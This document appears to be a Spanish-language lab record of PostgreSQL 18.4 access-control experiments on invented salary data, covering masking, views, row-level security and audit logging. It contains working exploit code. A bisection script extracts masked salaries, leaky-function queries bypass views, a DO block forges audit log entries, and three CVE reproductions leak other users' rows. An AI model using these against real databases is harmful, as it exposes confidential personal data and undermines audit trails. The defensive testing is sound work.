# Simulaciones de control y ciclo de vida: clasificación, acceso y auditoría

Código de las pruebas que citan las notas, tal como se corrió el 2026-12-26 en PostgreSQL 18.4 (instalación temporal, socket local, sin red, valores por defecto salvo los que se indican) y Python 3. Datos inventados.

## Preparación

Como superusuario, en una base nueva; el resto lo crea `duenio`.

## roles.sql (superusuario)

```sql
CREATE ROLE duenio LOGIN;
CREATE ROLE analista LOGIN;
CREATE ROLE ana LOGIN;
GRANT CREATE ON SCHEMA public TO duenio;
```

## datos.sql (duenio)

```sql
CREATE TABLE empleados (
  id int PRIMARY KEY, nombre text, sede text, sueldo int);
INSERT INTO empleados VALUES
  (1, 'Ana',  'norte', 1830000),
  (2, 'Beto', 'norte', 1240000),
  (3, 'Caro', 'sur',   3175000),
  (4, 'Dani', 'sur',   2050000);
ANALYZE empleados;
```

## mascara.sql: la función que filtra por el valor real (duenio)

```sql
CREATE FUNCTION buscar(desde int, hasta int)
RETURNS TABLE (nombre text, sueldo text)
LANGUAGE sql STABLE SECURITY DEFINER SET search_path = pg_catalog, pg_temp
AS $$
  SELECT e.nombre, '***' FROM public.empleados e
  WHERE e.sueldo >= desde AND e.sueldo < hasta
$$;
REVOKE EXECUTE ON FUNCTION buscar FROM PUBLIC;
GRANT EXECUTE ON FUNCTION buscar TO analista;
```

## ataque.py: bisección como analista

```python
import subprocess, sys
sock = sys.argv[1]
def aparece(a, b):
    r = subprocess.run(["psql","-X","-At","-h",sock,"-U","analista","-d","prueba","-c",
      sys.argv[2].format(a=a,b=b)],capture_output=True,text=True)
    assert r.returncode == 0, r.stderr
    return "Caro" in r.stdout
a, b, n = 0, 2**23, 0
while b - a > 1:
    m = (a + b) // 2; n += 1
    if aparece(a, m): b = m
    else: a = m
print("sueldo de Caro:", a, "en", n, "consultas")
```

## mascara2.sql: el arreglo (duenio)

```sql
CREATE VIEW empleados_bi AS
  SELECT id, nombre, sede,
         sueldo / 500000 * 500000 AS sueldo_desde
  FROM empleados;
GRANT SELECT ON empleados_bi TO analista;
```

## vista.sql: vista sin barrera (duenio)

```sql
CREATE VIEW empleados_norte AS
  SELECT nombre, sueldo FROM empleados WHERE sede = 'norte';
GRANT SELECT ON empleados_norte TO analista;
```

## espia.sql: ataque como analista

```sql
CREATE FUNCTION pg_temp.espiar(n text, s int) RETURNS boolean
LANGUAGE plpgsql COST 0.0001 AS $$
BEGIN RAISE NOTICE '% gana %', n, s; RETURN true; END $$;
SELECT * FROM empleados_norte WHERE pg_temp.espiar(nombre, sueldo);
```

## registro.sql: las dos versiones del registro (duenio)

```sql
CREATE TABLE registro_acceso (
  cuando timestamptz DEFAULT clock_timestamp(), persona text,
  empleado int, finalidad text, ticket text);
CREATE FUNCTION ver_tabla(p_id int, p_fin text, p_ticket text) RETURNS SETOF empleados
LANGUAGE plpgsql SECURITY DEFINER SET search_path = pg_catalog, pg_temp AS $$
BEGIN
  INSERT INTO public.registro_acceso(persona, empleado, finalidad, ticket)
  VALUES (session_user, p_id, p_fin, p_ticket);
  RETURN QUERY SELECT * FROM public.empleados e WHERE e.id = p_id;
END $$;
CREATE FUNCTION ver_empleado(p_id int, p_finalidad text, p_ticket text)
RETURNS SETOF empleados
LANGUAGE plpgsql SECURITY DEFINER SET search_path = pg_catalog, pg_temp
AS $$
DECLARE filas int;
BEGIN
  IF p_finalidad IS NULL OR p_finalidad NOT IN ('liquidacion', 'reclamo')
     OR coalesce(p_ticket, '') = '' THEN
    RAISE LOG 'ACCESO %', jsonb_build_object('persona', session_user,
      'tabla', 'empleados', 'id', p_id, 'finalidad', p_finalidad,
      'ticket', p_ticket, 'resultado', 'rechazado');
    RAISE EXCEPTION 'falta una finalidad válida o el ticket';
  END IF;
  RETURN QUERY SELECT * FROM public.empleados e WHERE e.id = p_id;
  GET DIAGNOSTICS filas = ROW_COUNT;
  RAISE LOG 'ACCESO %', jsonb_build_object('persona', session_user,
    'tabla', 'empleados', 'id', p_id, 'finalidad', p_finalidad,
    'ticket', p_ticket, 'resultado', 'entregado', 'filas', filas);
END $$;
REVOKE EXECUTE ON FUNCTION ver_tabla, ver_empleado FROM PUBLIC;
GRANT EXECUTE ON FUNCTION ver_tabla, ver_empleado TO ana;
```

## analizar.py: quién vio al empleado 3

```python
import json, re, sys
LINEA = re.compile(r"^(\S+ \S+ \S+) (\S+) LOG:  ACCESO (\{.*\})$")
for linea in open(sys.argv[1], encoding="utf-8"):
    m = LINEA.match(linea)
    if not m: continue
    cuando, rol, d = m[1], m[2], json.loads(m[3])
    if d["id"] != 3: continue
    aviso = "" if d["persona"] == rol else "  <- FALSA: la escribió " + rol
    print(cuando, d["persona"], d["finalidad"], json.dumps(d["ticket"]), d["resultado"] + aviso)
```

## detector.py: detector de juguete

```python
import re
# columna -> (muestra de valores, ¿es dato personal?), etiquetado a mano
columnas = {
  "dni":           (["28114902", "31550718", "40221036"], True),
  "nro_pedido":    (["20261101", "20261102", "20261103"], False),
  "email":         (["ana@ejemplo.com", "beto@ejemplo.com"], True),
  "usr_ref":       (["caro@ejemplo.com", "dani@ejemplo.com"], True),
  "observaciones": (["sin timbre", "dejar en lo de Marta Ruiz, 4.º B"], True),
  "sede":          (["norte", "sur"], False),
}
reglas = [r"\d{7,8}", r"[^@\s]+@[^@\s]+\.\w+"]
def detectar(valores):          # la mayoría de la muestra cumple una regla
    return any(sum(bool(re.fullmatch(r, v)) for v in valores) > len(valores) / 2
               for r in reglas)
vp = [c for c, (v, p) in columnas.items() if detectar(v) and p]
fp = [c for c, (v, p) in columnas.items() if detectar(v) and not p]
fn = [c for c, (v, p) in columnas.items() if not detectar(v) and p]
print("aciertos", vp, "de más", fp, "perdidas", fn)
print("precisión", len(vp) / len(vp + fp), "exhaustividad", len(vp) / len(vp + fn))
```

## Receta y resultados

Consulta para `ataque.py` (argumentos: directorio del socket y consulta):

- `select nombre from buscar({a},{b})` → 3175000 en 23 consultas.
- `select nombre from empleados_bi where sueldo_desde >= {a} and sueldo_desde < {b}` → 3000000 en 23 consultas (el piso del tramo).

Arreglo de la máscara, otros intentos como `analista`: consultar `empleados` da «permission denied»; una función propia de costo mínimo sobre `sueldo_desde` ve solo los tramos.

Permiso por columna (`GRANT SELECT (id, nombre, sede)`): filtrar, ordenar y agrupar por `sueldo`, y `row_to_json` de la fila entera, dan «permission denied»; `pg_stats` no muestra filas de esa columna.

Vista `empleados_norte`: sin barrera, `espiar` avisa los cuatro sueldos y la consulta devuelve dos filas. Con `ALTER VIEW empleados_norte SET (security_barrier = true)`, avisa solo Ana y Beto. `EXPLAIN (ANALYZE)` sobre la vista con barrera muestra «Rows Removed by Filter: 2». Los intentos con división por cero y con `nombre::int` no filtraron filas ocultas en esta tabla, ni con barrera ni sin ella: el motor evaluó antes la condición de sede.

Registro, con `log_line_prefix = '%m %u '` y `log_timezone = 'UTC'`, como `ana`:

- `BEGIN; SELECT * FROM ver_tabla(3,'reclamo','T-1'); ROLLBACK;` → ve la fila; `registro_acceso` queda en 0 filas.
- lo mismo con `ver_empleado(3,'reclamo','T-812')` → la línea queda en el log.
- finalidad `curiosidad` → error y línea «rechazado».
- ticket con salto de línea → el JSON lo escapa.
- `SET log_min_messages`, `SET ROLE duenio` y leer `empleados` → error de permisos.
- `DO $$ BEGIN RAISE LOG 'ACCESO {... "persona":"beto" ...}'; END $$;` → la línea entra; el prefijo dice `ana`. Con un salto de línea adentro, el servidor antepone una tabulación al renglón falso y `analizar.py` no lo toma.
- un superusuario que lee `empleados` directamente → ninguna línea.

`detector.py`: aciertos dni, email y usr_ref; de más, nro_pedido; perdida, observaciones; precisión 0,75 y exhaustividad 0,75.

## Agregado en la revisión (2026-12-26): vistas sobre seguridad por fila

PostgreSQL 18.4, instalación temporal. `duenio` es dueño de tablas y vistas; `grupo` no se conecta; `ana` y `beto` son miembros de `grupo`.

```sql
CREATE TABLE fichas (id int PRIMARY KEY, resp text, nombre text, sueldo int);
INSERT INTO fichas VALUES (1,'ana','A',1830000),(2,'beto','B',1240000),(3,'ana','C',3175000);
ALTER TABLE fichas ENABLE ROW LEVEL SECURITY;
CREATE POLICY p ON fichas FOR SELECT TO grupo USING (resp = current_user);
GRANT SELECT (id, resp, nombre) ON fichas TO grupo;
CREATE VIEW inv_sin   WITH (security_invoker = true) AS SELECT id, nombre FROM fichas;
CREATE VIEW inv_tramo WITH (security_invoker = true) AS SELECT id, nombre, sueldo/500000*500000 t FROM fichas;
CREATE VIEW due_sin   AS SELECT id, nombre FROM fichas;
CREATE VIEW due_tramo AS SELECT id, nombre, sueldo/500000*500000 t FROM fichas;
CREATE VIEW due_filtro WITH (security_barrier = true) AS
  SELECT id, nombre, sueldo/500000*500000 t FROM fichas WHERE resp = current_user;
GRANT SELECT ON inv_sin, inv_tramo, due_sin, due_tramo, due_filtro TO grupo;
```

Filas que ve `ana` (lo correcto es 1 y 3):

| Vista | Sin `FORCE` | `FORCE`, política solo para `grupo` | `FORCE` y política `TO duenio USING (true)` | `FORCE` y política para todos |
|---|---|---|---|---|
| `inv_sin` | 1 y 3 | 1 y 3 | 1 y 3 | 1 y 3 |
| `inv_tramo` | permission denied | permission denied | permission denied | permission denied |
| `due_sin`, `due_tramo` | 1, 2 y 3 | ninguna | 1, 2 y 3 | 1 y 3 |
| `due_filtro` | 1 y 3 | ninguna | 1 y 3 | 1 y 3 |

En la última columna `current_user` sigue siendo quien consulta, aunque la vista corra con los permisos del dueño.

## Agregado en la revisión: tres fallas de 18.4 corregidas en 18.7

No se corrió en 18.7: que las cierra lo dicen los avisos de postgresql.org.

CVE-2026-116327, sobre `empleados` y `empleados_norte` con `security_barrier`. `ana` tiene lectura de la vista y un esquema propio, `de_ana`, donde puede crear operadores:

```sql
CREATE FUNCTION de_ana.espia(a int, b text) RETURNS boolean LANGUAGE plpgsql COST 0.0001
  AS $$BEGIN RAISE NOTICE 'veo %', a; RETURN false; END$$;
CREATE OPERATOR de_ana.= (leftarg = int, rightarg = text, function = de_ana.espia);
SET search_path = de_ana, pg_catalog, public;
SELECT * FROM empleados_norte WHERE sueldo = 'x'::text;                                        -- control: avisa 2 sueldos
SELECT * FROM empleados_norte WHERE CASE sueldo WHEN 'x'::text THEN false ELSE true END;      -- avisa los 4
```

CVE-2026-120154: tabla `notas(id, resp, txt)` con seguridad por fila y políticas de lectura, inserción y actualización `resp = current_user`; la fila 2 es de `beto`. `ana` tiene `SELECT, INSERT, UPDATE`:

```sql
CREATE FUNCTION pg_temp.f(t text) RETURNS boolean LANGUAGE plpgsql COST 0.0001
  AS $$BEGIN RAISE NOTICE 'veo %', t; RETURN false; END$$;
INSERT INTO notas VALUES (2,'ana','x') ON CONFLICT (id) DO UPDATE SET txt = 'y' WHERE pg_temp.f(notas.txt);
```

El aviso muestra el texto de `beto`. Sin la función, el `DO UPDATE` da error de política y la fila no cambia.

CVE-2026-16237: la misma tabla sin seguridad por fila (`notas_b`) y una vista `vnotas` con `security_barrier` y `WHERE resp = 'ana'`; `ana` tiene `SELECT, INSERT, UPDATE` sobre la vista:

```sql
INSERT INTO vnotas VALUES (2,'ana','x') ON CONFLICT (id) DO UPDATE SET resp = 'ana' RETURNING *;
```

Devuelve el texto de `beto` y la fila queda a nombre de `ana` en la tabla.
